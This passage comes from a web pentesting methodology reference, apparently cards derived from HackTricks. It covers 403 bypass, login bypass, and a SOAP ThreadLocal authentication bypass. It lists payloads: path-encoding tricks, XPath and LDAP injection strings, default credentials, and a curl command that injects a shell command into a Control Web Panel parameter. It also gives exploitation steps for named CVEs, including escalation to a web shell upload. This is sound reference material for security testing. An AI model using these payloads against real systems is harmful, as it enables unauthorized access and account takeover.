- Canonicalization/routing after the ACL decision (path encoding, Go CONNECT)
- Proxy enforces restriction while backend applies different rules (smuggling, hop-by-hop)
- Percent-encoded ordinary characters decoded later by routing
- Self-contained tokens (JWT/refresh) trusted until exp despite revoked permissions
- Static-file middleware ahead of auth middleware
- Archive.org / direct IP / CNAME / protocol swap to reach the file another way


## Payloads
```
curl --path-as-is -X CONNECT http://host/../flag
X-Original-URL: /admin/console   /   X-Rewrite-URL: /admin/console
/%2e/path  ·  /%252e/path  ·  /%ef%bc%8fpath
site.com/.;/secret  ·  site.com//;//secret  ·  site.com/secret.json
{"id":[111]}  ·  {"id":{"id":111}}  ·  user_id=ATTACKER_ID&user_id=VICTIM_ID
?id=124&isAdmin=true
X-HTTP-Method-Override: PUT
Common creds: admin/admin, admin/password, root/toor, test/test, guest/guest
```


## Tools
- byp4xx (lobuhi)
- bypass-403 (iamj0ker)
- forbiddenpass (gotr00t0day)
- 403 Bypasser (Burp BApp)
- Forbidden Buster (Sn1r)
- NoMoreForbidden (akinerk)
- fuzzhttpbypass (carlospolop)
- curl --path-as-is
- SecLists Unicode.txt and User-Agents fuzz list


## Notes
- Only use state-changing methods when scope permits.
- Stale-authorization maps to OWASP ASVS 5.0 8.3.2 (authorization-decision changes must apply immediately); token lifetime alone doesn't eliminate the issue.
- A different response across methods/paths is only an indicator — confirm it crosses an authz boundary.
- MapStaticAssets endpoints in .NET 9+ are subject to endpoint authorization; check for ShortCircuit()/anonymous metadata.


## Related
- special-http-headers.md
- abusing-hop-by-hop-headers.md
- proxy-waf-protections-bypass.md#percent-encoded-ordinary-characters
- http-request-smuggling/
- hacking-jwt-json-web-tokens.md#duration
- oauth-to-account-takeover.md#refresh-token-rotation-and-reuse-detection
- reset-password.md
- soap-jax-ws-threadlocal-auth-bypass.md
- debug-and-admin-endpoints.md

---

<!-- card:login-bypass.md -->
### ▸ Login Bypass
*source: `methodology/cards/vuln/login-bypass.md`*

# Login Bypass

`pentesting-web/login-bypass/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/login-bypass/README.md)

> Techniques to defeat login/authentication checks: parameter tricks, injection-based auth bypass, execution-after-redirect, client-side-only auth, shared-handler internal-flag trust, and bcrypt 72-byte truncation.

## Fire when you see (fingerprints)
- Login form / login API accepting user & pwd params
- Node.js/Express backend with mysqljs/mysql (object-to-SQL)
- ASP.NET pages: __VIEWSTATE, 'Object moved' redirect body, Response.Redirect(url,false)+CompleteRequest()
- PHP apps using header('Location:') without exit; module= dispatch params
- CWP / Control Web Panel on port 2083; /cgi-mod/index.cgi (Barracuda ESG)
- WebObjects apps: /WebObjects/*.woa, x-webobjects-session-id, XSRF-TOKEN (SolarWinds WHD)
- SPA bundles referencing authRequired, beforeEach, isUserLoggedIn, localStorage token, role/groups/is_active/PluginId/TimeoutStatus
- Long username/email login (>=52 chars) -> bcrypt combined-key truncation (Okta AD/LDAP delega auth)


## Detection
- Omit params / send only 1; access restricted pages directly; read HTML comments
- Change Content-Type to JSON, send booleans; try JSON body with GET request
- PHP comparison: user[]=a&pwd=b, user=a&pwd[]=b, user[]=a&pwd[]=b
- Node object parsing: password[password]=1 or {"password":{"password":1}}
- EAR check: curl -kisS --max-redirs 0 target.aspx; grep Location/__VIEWSTATE/'Object moved'/Content-Length vs normal redirect
- PHP EAR: request module that runs file-scope include despite 302
- Whole-URL substring exemption: add exempt filename (index.php) in query of protected endpoint
- bcrypt truncation: login once with correct pw to seed cache, then wrong pw with long identifier via cached/fallback path


## Exploitation
- SQL / NoSQL / XPath / LDAP injection authentication bypass
- Node mysqljs object injection producing chained comparison evaluating true (need valid username)
- Execution After Redirect (CWE-698) in ASP.NET and PHP: protected handler runs despite 30x
- Whole-URL substring login exemption (strpos on raw URL incl query string)
- Failed password-change action that still runs later module dispatch (Barracuda ESG)
- Stateful component selection via /ajax/ query whitelist bypass (SolarWinds WHD -> LoginPref)
- Client-controlled internal-call flag skips credential check in shared API handler (AhsayCBS)
- Client-side-only SPA auth: forge storage/JSON/response fields, call API directly
- bcrypt 72-byte truncation of combined userId+username+password cache key -> any password matches


## Escalation
- EAR -> config access -> writable IIS webroot -> upload shell.aspx (archive extraction restores extension)
- EAR config write + privileged loopback API -> RCE
- Component-route bypass -> AjaxProxy -> Java JSON-RPC deserialization
- Password-change probe + backup-upload handler -> config write -> Perl backtick command injection
- SPA auth bypass -> unlock UI / privileged write actions server accepts


## Bypasses
- JSON content-type + boolean values; GET-with-JSON-body when POST rejected
- Array/object params to confuse PHP/Node comparison
- Do not follow redirects (--max-redirs 0) to observe protected body after 302
- sandbox="allow-forms allow-scripts" without allow-top-navigation defeats frame-busting (ref clickjacking)
- stringifyObjects:true mitigates mysqljs - absence indicates vuln


## Payloads
```
user[]=a&pwd=b
password[password]=1 / {"password":{"password":1}}
XPath: ' or '1'='1 , ' or 1]%00 , 'or contains(name,'adm') or'
LDAP: * , *)(& , *))%00 , admin)(!(&(|
curl -ski --max-redirs 0 'https://target:2083/<acct>/index.php?module=phpini_editor&acc=addlabelphpiniadv' --data-urlencode 'hfilename=x ; id > /tmp/cwp-proof ; echo'
/helpdesk/WebObjects/Helpdesk.woa/wo/test.wo/<wosid>/1.0?badparam=/ajax/&wopage=LoginPref
POST /cgi-mod/index.cgi user=admin&new_password=one&retype_password=two
sessionStorage.setItem("userInfo", JSON.stringify({}))
```


## Tools
- HTLogin (github.com/akinerkisa/HTLogin)
- Cewl (dictionary gen)
- Burp Suite
- curl --max-redirs 0 / --path-as-is
- watchTowr ShareFile CVE-2026-2699 detector


## Notes
- CVEs referenced: ShareFile CVE-2026-2699/2701, NetAlertX CVE-2024-46506, SolarWinds WHD CVE-2025-40551, AhsayCBS CVE-2026-105133/105134, Barracuda ESG CVE-2026-116606/111560
- autocomplete disabling valid value is 'off' not 'false'; use current-password/new-password/one-time-code
- Okta advisory: username >=52 chars + populated cache + no MFA = any-password auth


## Related
- sql-login-bypass.md
- nosql-injection.md
- xpath-injection.md
- ldap-injection.md
- open-redirect.md
- file-upload/README.md (zip/tar auto-decompress)
- iis-internet-information-services.md (writable webroot)
- web-api-pentesting.md
- hacking-with-cookies (session puzzling)
- proxmox-ve.md

---

<!-- card:soap-jax-ws-threadlocal-auth-bypass.md -->
### ▸ SOAP/JAX-WS ThreadLocal Authentication Bypass
*source: `methodology/cards/vuln/soap-jax-ws-threadlocal-auth-bypass.md`*

# SOAP/JAX-WS ThreadLocal Authentication Bypass

`pentesting-web/soap-jax-ws-threadlocal-auth-bypass.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/soap-jax-ws-threadlocal-auth-bypass.md)

> Middleware that caches the authenticated Subject/Principal in a static ThreadLocal and only refreshes it when a proprietary SOAP header is present lets header-less requests inherit a prior privileged identity on a recycled worker thread.

## Fire when you see (fingerprints)
- SOAP/JAX-WS endpoints on WebLogic / JBoss / GlassFish (worker-thread recycling app servers)
- Proprietary/custom SOAP auth header (e.g. mySubjectHeader) rather than standard WS-Security
- Endpoints that block ?wsdl but still accept POSTed SOAP bodies
- EAR/WAR/EJB artifacts with handler chains (e.g. LoginHandlerChain.xml), @WebService annotations
- Handler code storing identity in a static ThreadLocal (e.g. SubjectHolder.setSubject())
- HID ActivID/IASP 8.6–8.7 (HID-PSA-2025-002); paths like /ac-iasp-backend-jaxws/UserManager, /aiconsole, /ssp


## Detection
- Enumerate reverse-proxy/routing rules for hidden SOAP trees that reject ?wsdl but accept POSTs
- Unpack EAR/WAR/EJB (unzip *.ear); inspect application.xml, web.xml, @WebService annotations, handler chains for the handler class, SOAP header QName, backing EJB names
- Brute-force ServiceName?wsdl paths or import recovered WSDL with Burp Wsdler to generate baseline envelopes
- Review handler sources for ThreadLocal keepers (SubjectHolder.setSubject()) never cleared when the auth header is missing/malformed
- Validate by attaching JDWP debugger (or JFR/BTrace) to watch SubjectHolder.getSubject() contents before/after each call and confirm a header-less request inherited a prior admin Subject


## Exploitation
- Send a valid request WITH the proprietary header to learn normal response codes and invalid-token errors
- Resend the same well-formed SOAP body OMITTING the header, respecting required namespaces so the handler exits cleanly
- Loop the header-less request; when it lands on a thread that previously executed a privileged action, the reused Subject unlocks protected operations (user/credential managers)
- Prime many threads with authenticated context first (spam /ssp, or log into /aiconsole as admin in another tab), then flood header-less SOAP bodies with high parallelism + Keep-Alive to maximize thread-reuse probability


## Escalation
- Unauthenticated → inherited admin Subject → createUser + importCredential to plant a rogue administrator (HID in-field PoC: getUsers to leak, then createUser/importCredential)
- Full appliance/identity-system compromise via credential managers


## Payloads
```
POST /ac-iasp-backend-jaxws/UserManager with <soapenv:Header/> (empty) and <jax:findUserIds><arg0></arg0><arg1>spl*</arg1></jax:findUserIds> body — no auth header
```


## Tools
- Burp Suite Wsdler
- JDWP (-agentlib:jdwp=transport=dt_socket,server=y,address=5005,suspend=n)
- JFR
- BTrace


## Notes
- Root cause: handler only calls SubjectHolder.setSubject() when custom header present; never clears on absent/malformed header, so previous request's context survives on the pooled thread
- Reliability depends on worker-thread reuse — concurrency and connection keep-alive increase hit rate
- 2025 real-world instance: Synacktiv HID ActivID/IASP, advisory HID-PSA-2025-002


## Related
- network-services-pentesting/pentesting-web/README.md (80,443 web methodology)

---

